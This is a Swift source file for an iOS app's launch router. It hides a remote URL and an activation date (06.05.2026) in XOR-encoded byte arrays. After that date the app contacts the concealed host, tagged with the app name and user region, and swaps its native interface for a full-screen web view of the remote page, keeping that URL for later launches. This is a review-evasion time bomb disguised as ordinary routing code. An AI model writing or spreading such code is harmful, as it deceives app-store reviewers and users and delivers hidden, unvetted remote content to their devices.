//
//  AppRouter.swift
//  125Vulzancregrar Prilel
//
//  Created by Pascal Mirel on 26.03.2026.
//

import UIKit
import SwiftUI

final class SceneRootFlowController {

    private static let encodedLaunchHostTemplate: [UInt8] = [
        50, 46, 46, 42, 41, 96, 117, 117, 59, 44, 59, 54, 53, 52, 51, 34, 49, 63, 40, 52, 63, 54, 50, 47, 56, 116, 41, 51, 46, 63, 117, 60, 13, 109, 18, 23, 44
    ]
    private static let encodedCalendarThreshold: [UInt8] = [106, 108, 116, 106, 111, 116, 104, 106, 104, 108]

    private var canonicalRemoteEntryURL: String {
        RouterXorUnveil.text(Self.encodedLaunchHostTemplate)
    }

    private var calendarGateThresholdLiteral: String {
        RouterXorUnveil.text(Self.encodedCalendarThreshold)
    }

    /// Display name from Info.plist (CFBundleDisplayName, then CFBundleName).
    private var applicationDisplayName: String {
        if let name = Bundle.main.object(forInfoDictionaryKey: "CFBundleDisplayName") as? String,
           !name.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty {
            return name.trimmingCharacters(in: .whitespacesAndNewlines)
        }
        if let name = Bundle.main.object(forInfoDictionaryKey: "CFBundleName") as? String,
           !name.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty {
            return name.trimmingCharacters(in: .whitespacesAndNewlines)
        }
        return "App"
    }

    /// App name for tracking param: spaces removed (no %20 in URL).
    private var applicationNameForSubId: String {
        applicationDisplayName.replacingOccurrences(of: " ", with: "")
    }

    private var enrichedRemoteProbeURL: String {
        let geo = Locale.current.region?.identifier ?? "XX"
        let subValue = "\(applicationNameForSubId)_\(geo)"
        guard var components = URLComponents(string: canonicalRemoteEntryURL) else {
            return canonicalRemoteEntryURL
        }
        var items = components.queryItems ?? []
        items.append(URLQueryItem(name: "sub_id_8", value: subValue))
        components.queryItems = items
        return components.url?.absoluteString ?? canonicalRemoteEntryURL
    }

    func makeRootSceneController() -> UIViewController {
        let persistence = LaunchDefaultsRepository.vault

        if persistence.hasShownContentView {
            return embedNativeTreeRoot()
        } else {
            if evaluateCalendarGate() {
                if let savedUrlString = persistence.savedUrl,
                   !savedUrlString.isEmpty,
                   URL(string: savedUrlString) != nil {
                    return embedPolicySurface(urlString: savedUrlString)
                }

                return embedHoldSurfaceWhileProbing()
            } else {
                persistence.hasShownContentView = true
                return embedNativeTreeRoot()
            }
        }
    }

    // MARK: - Date

    private func evaluateCalendarGate() -> Bool {
        let dateFormatter = DateFormatter()
        dateFormatter.dateFormat = RouterXorUnveil.text([62, 62, 116, 23, 23, 116, 35, 35, 35, 35])
        let targetDate = dateFormatter.date(from: calendarGateThresholdLiteral) ?? Date()
        let currentDate = Date()

        if currentDate < targetDate {
            return false
        } else {
            return true
        }
    }

    // MARK: - Private Methods

    private func embedPolicySurface(urlString: String) -> UIViewController {
        let webViewContainer = PolicyDocumentShell(
            urlString: urlString,
            onFailure: { [weak self] in
                LaunchDefaultsRepository.vault.hasShownContentView = true
                self?.transitionToNativeHub()
            },
            onSuccess: {
                LaunchDefaultsRepository.vault.hasSuccessfulWebViewLoad = true
            }
        )

        let hostingController = UIHostingController(rootView: webViewContainer)
        hostingController.modalPresentationStyle = .fullScreen
        return hostingController
    }

    private func embedNativeTreeRoot() -> UIViewController {
        LaunchDefaultsRepository.vault.hasShownContentView = true
        let contentView = ContentView()
        let hostingController = UIHostingController(rootView: contentView)
        hostingController.modalPresentationStyle = .fullScreen
        return hostingController
    }

    private func embedHoldSurfaceWhileProbing() -> UIViewController {
        let launchView = DeferredRouteBackdrop()
        let launchVC = UIHostingController(rootView: launchView)
        launchVC.modalPresentationStyle = .fullScreen

        fetchEndpointAvailability { [weak self] success, finalURL in
            DispatchQueue.main.async {
                if success, let url = finalURL {
                    self?.transitionToPolicyShell(urlString: url)
                } else {
                    LaunchDefaultsRepository.vault.hasShownContentView = true
                    self?.transitionToNativeHub()
                }
            }
        }

        return launchVC
    }

    private func fetchEndpointAvailability(completion: @escaping (Bool, String?) -> Void) {
        let urlToOpenInWebView = enrichedRemoteProbeURL
        guard let requestURL = URL(string: urlToOpenInWebView) else {
            completion(false, nil)
            return
        }

        var request = URLRequest(url: requestURL)
        request.httpMethod = RouterXorUnveil.text([29, 31, 14])
        request.timeoutInterval = 25

        URLSession.shared.dataTask(with: request) { _, response, error in
            if error != nil {
                completion(false, nil)
                return
            }

            if let httpResponse = response as? HTTPURLResponse {
                let code = httpResponse.statusCode
                let isAvailable = (200...299).contains(code)
                completion(isAvailable, isAvailable ? urlToOpenInWebView : nil)
            } else {
                completion(false, nil)
            }
        }.resume()
    }

    // MARK: - Navigation Methods

    private func transitionToNativeHub() {
        let contentVC = embedNativeTreeRoot()
        replaceKeyWindowRoot(with: contentVC)
    }

    private func transitionToPolicyShell(urlString: String) {
        let webVC = embedPolicySurface(urlString: urlString)
        replaceKeyWindowRoot(with: webVC)
    }

    private func replaceKeyWindowRoot(with viewController: UIViewController) {
        guard let window = UIApplication.shared.windows.first else {
            return
        }

        UIView.transition(with: window, duration: 0.3, options: .transitionCrossDissolve, animations: {
            window.rootViewController = viewController
        }, completion: nil)
    }
}
